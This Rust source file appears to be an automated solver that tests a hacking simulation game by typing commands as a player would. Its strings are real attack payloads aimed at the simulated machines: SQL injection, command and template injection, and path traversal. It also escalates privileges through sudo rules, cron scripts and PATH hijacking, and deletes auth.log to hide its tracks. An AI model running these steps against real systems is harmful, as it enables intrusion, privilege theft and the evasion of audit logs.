//! A player that only types commands and reads what appears on screen.
//!
//! It never looks inside the simulation: if it wins, a person can win with the
//! same information. It asks for no hint and takes no module.

mod way_in;

use engine::{Game, Line, Outcome, Seed};

pub struct Run {
    pub seed: Seed,
    pub outcome: Outcome,
    pub minutes: u32,
    pub detection: f32,
    pub peak: f32,
    /// Everything typed and shown, to understand a failure.
    pub log: String,
    /// The typed lines alone, passwords included.
    pub typed: Vec<String>,
    /// Why the solver gave up, if it did.
    pub stuck: Option<String>,
    /// The first public server: its address, and the port of its web site.
    pub way_in: Option<(String, u16)>,
}

/// Why a step failed, in words.
type Step<T> = Result<T, String>;

/// Detection above which the solver prefers slow scans.
const LOUD_UNTIL: f32 = 20.0;

struct Solver {
    game: Game,
    log: String,
    typed: Vec<String>,
    peak: f32,
    /// Addresses of the traps and of the machines already owned.
    avoid: Vec<String>,
    key: Option<Key>,
    passphrase: Option<String>,
    way_in: Option<(String, u16)>,
}

struct Key {
    path: String,
    /// The machine that holds it, as named by the prompt.
    host: String,
    core: String,
}

pub fn solve(seed: Seed) -> Run {
    attempt(seed, Solver::play)
}

/// Plays the start only, up to the scan of the first public server.
pub fn find_way_in(seed: Seed) -> Run {
    attempt(seed, |solver| {
        let door = solver.find_door()?;
        solver.scan(&door).map(|_| ())
    })
}

fn attempt(seed: Seed, play: impl Fn(&mut Solver) -> Step<()>) -> Run {
    let game = Game::new(seed);
    let total = game.minutes_left();
    let mut solver = Solver {
        game,
        log: String::new(),
        typed: Vec::new(),
        peak: 0.0,
        avoid: Vec::new(),
        key: None,
        passphrase: None,
        way_in: None,
    };
    let stuck = play(&mut solver).err();
    Run {
        seed,
        outcome: solver.game.outcome(),
        minutes: total - solver.game.minutes_left(),
        detection: solver.game.detection(),
        peak: solver.peak,
        log: solver.log,
        typed: solver.typed,
        stuck,
        way_in: solver.way_in,
    }
}

/// The text of some lines, as a player reads it.
fn shown(lines: &[Line]) -> String {
    lines
        .iter()
        .map(|line| format!("{}\n", line.text))
        .collect()
}

impl Solver {
    /// Types a line and returns what appears.
    fn run(&mut self, line: &str) -> String {
        let prompt = self.game.prompt().text;
        self.typed.push(line.to_string());
        let turn = self.game.submit(line);
        let text = shown(&turn.lines);
        self.peak = self.peak.max(self.game.detection());
        self.log += &format!(
            "{prompt} {line}\n{text}[+{} min, {:+.1}% -> {:.1}%]\n",
            turn.minutes,
            turn.detection,
            self.game.detection()
        );
        if !self.game.module_offer().is_empty() {
            self.game.choose_module(None);
        }
        text
    }

    fn play(&mut self) -> Step<()> {
        // One machine of the DMZ is enough to go further.
        let door = self.find_door()?;
        self.take_first(&[door])?;
        let inside = self.inner_range()?;
        let targets = self.sweep(&inside)?;
        while self.key.is_none() || self.passphrase.is_none() {
            self.take_first(&targets)?;
        }
        self.open_core()
    }

    fn sweep(&mut self, range: &str) -> Step<Vec<String>> {
        let text = self.run(&format!("nmap {range}"));
        let own = self.run("ip a");
        let base = range.trim_end_matches("0/24");
        let found: Vec<String> = text
            .split_whitespace()
            .filter(|word| word.starts_with(base) && !word.contains('/'))
            .filter(|ip| !own.contains(&format!("{ip}/")))
            .map(str::to_string)
            .collect();
        if found.is_empty() {
            return Err(format!("nothing in {range}"));
        }
        Ok(found)
    }

    /// The network this machine sees and the relay does not.
    fn inner_range(&mut self) -> Step<String> {
        let text = self.run("ip a");
        let address = text
            .lines()
            .rev()
            .find_map(|line| line.trim().strip_prefix("inet "))
            .and_then(|line| line.split('/').next())
            .and_then(|ip| ip.rsplit_once('.'))
            .ok_or("no second address")?;
        Ok(format!("{}.0/24", address.0))
    }

    /// Takes the first machine of the list that is worth it.
    fn take_first(&mut self, targets: &[String]) -> Step<()> {
        for ip in targets {
            if self.avoid.contains(ip) {
                continue;
            }
            self.avoid.push(ip.clone());
            let (scan, port) = self.scan(ip)?;
            let systems = ["Ubuntu", "Debian", "Windows", "Microsoft"];
            if systems.iter().filter(|name| scan.contains(**name)).count() > 1 {
                continue;
            }
            let (user, password) = self.web(&format!("{ip}:{port}"))?;
            self.run(&format!("ssh {user}@{ip}"));
            self.run(&password);
            self.expect_prompt(&format!("{user}@"))?;
            self.become_root(&user)?;
            self.loot();
            return Ok(());
        }
        Err("no target left".to_string())
    }

    /// Scans a machine. Returns the screen, and the port of the web site.
    fn scan(&mut self, target: &str) -> Step<(String, u16)> {
        // Fast while nobody listens, slow once the gauge has moved.
        let speed = if self.game.detection() < LOUD_UNTIL {
            ""
        } else {
            "-T1 "
        };
        let scan = self.run(&format!("nmap {speed}{target}"));
        let port = scan
            .lines()
            .find(|line| line.contains(" http "))
            .and_then(|line| line.split('/').next()?.parse().ok())
            .ok_or(format!("no web site on {target}"))?;
        let address = scan.split(['(', ')']).nth(1).unwrap_or(target).to_string();
        self.way_in.get_or_insert((address, port));
        Ok((scan, port))
    }

    fn expect_prompt(&self, start: &str) -> Step<()> {
        let prompt = self.game.prompt().text;
        if prompt.starts_with(start) {
            Ok(())
        } else {
            Err(format!("expected a shell as {start}, got {prompt}"))
        }
    }

    // ----- Web sites -----

    fn web(&mut self, site: &str) -> Step<(String, String)> {
        let page = self.run(&format!("curl http://{site}/"));
        let links: Vec<&str> = page
            .split("href=\"")
            .skip(1)
            .filter_map(|part| part.split('"').next())
            .collect();
        let first = links.first().ok_or("no link on the site")?;
        let (start, value) = first.split_once('=').ok_or("no parameter")?;
        let base = format!("http://{site}{start}=");
        let text = if value.parse::<u32>().is_ok() {
            return self.sql(&base);
        } else if value.ends_with(".txt") {
            self.included_file(site, &links, &base)?
        } else if value.contains("127.0.0.1") {
            self.run(&format!("curl '{base}x;grep -r DEPLOY .'"))
        } else {
            self.run(&format!("curl '{base}{{{{config}}}}'"))
        };
        let field = |name: &str| {
            let after = text.split(name).nth(1)?;
            let value = after.trim_start_matches(['=', '\'', ':', ' ']);
            let end = value.find(['\'', '\n', ' ', ','])?;
            Some(value[..end].to_string())
        };
        match (field("DEPLOY_USER"), field("DEPLOY_PASS")) {
            (Some(user), Some(password)) => Ok((user, password)),
            _ => Err("no password in the settings".to_string()),
        }
    }

    fn included_file(&mut self, site: &str, links: &[&str], base: &str) -> Step<String> {
        for link in links {
            let text = self.run(&format!("curl http://{site}{link}"));
            let Some(file) = text
                .split("moved to ")
                .nth(1)
                .and_then(|rest| rest.split(',').next())
            else {
                continue;
            };
            for depth in 1..4 {
                let up = "../".repeat(depth);
                let text = self.run(&format!("curl {base}{up}{file}"));
                if text.contains("DEPLOY_PASS") {
                    return Ok(text);
                }
            }
        }
        Err("the settings file stays hidden".to_string())
    }

    fn sql(&mut self, base: &str) -> Step<(String, String)> {
        let error = self.run(&format!("curl \"{base}'\""));
        let query = error.split("Query: ").nth(1).ok_or("no SQL error")?;
        let columns = query
            .split(" FROM ")
            .next()
            .unwrap_or("")
            .matches(',')
            .count()
            + 1;
        let quote = if query.contains("''") { "'" } else { "" };
        let filler = ", 1".repeat(columns - 1);
        let mut ask = |what: &str, from: &str| -> Vec<String> {
            self.run(&format!(
                "curl \"{base}0{quote} UNION SELECT {what}{filler} FROM {from} -- \""
            ))
            .split("<li>")
            .skip(1)
            .filter_map(|row| row.split(" | ").next())
            .map(str::to_string)
            .collect()
        };
        let fields = ask(
            "concat(table_name, '/', column_name)",
            "information_schema.columns",
        );
        // The table without a "label" column is the one with the accounts.
        let accounts: Vec<(&str, &str)> = fields
            .iter()
            .filter_map(|field| field.split_once('/'))
            .filter(|(table, _)| !fields.contains(&format!("{table}/label")))
            .collect();
        let [(table, login), (_, digest)] = accounts[..] else {
            return Err("no table with accounts".to_string());
        };
        let rows = ask(&format!("concat({login}, '/', {digest})"), table);
        let (user, hash) = rows
            .first()
            .and_then(|row| row.split_once('/'))
            .ok_or("no account")?;
        let cracked = self.run(&format!("crack {hash}"));
        let password = cracked
            .split_whitespace()
            .nth(1)
            .ok_or("hash not cracked")?;
        Ok((user.to_string(), password.to_string()))
    }

    // ----- From user to root -----

    fn become_root(&mut self, user: &str) -> Step<()> {
        let rules = self.run("sudo -l");
        if let Some(rule) = rules.split("NOPASSWD: ").nth(1) {
            self.use_sudo(user, rule.trim());
            return self.expect_prompt("root@");
        }
        let backups = self.run("grep -r root: /var/backups");
        if let Some(hash) = backups.split(':').find(|part| part.len() == 32) {
            let text = self.run(&format!("crack {hash}"));
            let password = text.split_whitespace().nth(1).unwrap_or("").to_string();
            self.run("su");
            self.run(&password);
            return self.expect_prompt("root@");
        }
        let table = self.run("cat /etc/crontab");
        for line in table.lines().filter(|line| line.contains(".sh")) {
            let words: Vec<&str> = line.split_whitespace().collect();
            let (Some(every), Some(script)) = (words.first(), words.last()) else {
                continue;
            };
            let every = every.trim_start_matches("*/");
            self.run(&format!("echo 'chmod u+s /bin/bash' >> {script}"));
            self.run(&format!("wait {every}"));
            self.run("bash -p");
            return self.expect_prompt("root@");
        }
        let tools = self.run("find /usr/local -perm -4000");
        for tool in tools.lines().filter(|line| line.starts_with('/')) {
            let text = self.run(&format!("strings {tool}"));
            // A line of several words that starts with a bare command name.
            let command = text.lines().find_map(|line| {
                let (first, _) = line.trim().split_once(' ')?;
                ["tar", "systemctl", "gzip", "df"]
                    .contains(&first)
                    .then_some(first)
            });
            if let Some(command) = command {
                self.run(&format!(
                    "cp /bin/bash /tmp/shell; echo 'bash -p' > /tmp/{command}"
                ));
                self.run(&format!("chmod +x /tmp/{command}; export PATH=/tmp:$PATH"));
                self.run(tool);
                return self.expect_prompt("root@");
            }
        }
        Err("no way to root".to_string())
    }

    fn use_sudo(&mut self, user: &str, rule: &str) {
        match rule.rsplit('/').next() {
            Some("find") => {
                self.run("sudo find /etc/hostname -exec /bin/bash \\;");
            }
            Some("cp") => {
                self.run(&format!("echo '{user} ALL=(ALL) ALL' > /tmp/rules"));
                self.run("sudo cp /tmp/rules /etc/sudoers");
                self.run("sudo bash");
            }
            _ => {
                self.run("sudo chmod u+s /bin/bash");
                self.run("bash -p");
            }
        }
    }

    // ----- As root -----

    fn loot(&mut self) {
        self.run("rm /var/log/auth.log");
        let text = self.run("grep -r core-01 /root");
        if let Some(rest) = text.split("again: ").nth(1) {
            self.passphrase = rest.lines().next().map(str::to_string);
        }
        let core = text.split("core-01 is at ").nth(1);
        let path = text.split("my key, in ").nth(1);
        if let (Some(core), Some(path)) = (core, path) {
            let end = |text: &str| {
                let word = text.split_whitespace().next().unwrap_or("");
                word.trim_end_matches('.').to_string()
            };
            self.key = Some(Key {
                path: end(path),
                host: self
                    .game
                    .prompt()
                    .text
                    .split(':')
                    .next()
                    .unwrap_or("")
                    .to_string(),
                core: end(core),
            });
        }
    }

    fn open_core(&mut self) -> Step<()> {
        let (Some(key), Some(passphrase)) = (self.key.take(), self.passphrase.take()) else {
            return Err("no key".to_string());
        };
        // Back to the shell that can read the key.
        for _ in 0..20 {
            if self.game.prompt().text.starts_with(&key.host) {
                break;
            }
            self.run("exit");
        }
        self.expect_prompt(&key.host)?;
        self.run(&format!("ssh -i {} root@{}", key.path, key.core));
        self.run(&passphrase);
        self.run("cat /root/flag.txt");
        if self.game.outcome() == Outcome::Won {
            Ok(())
        } else {
            Err("the flag did not appear".to_string())
        }
    }
}
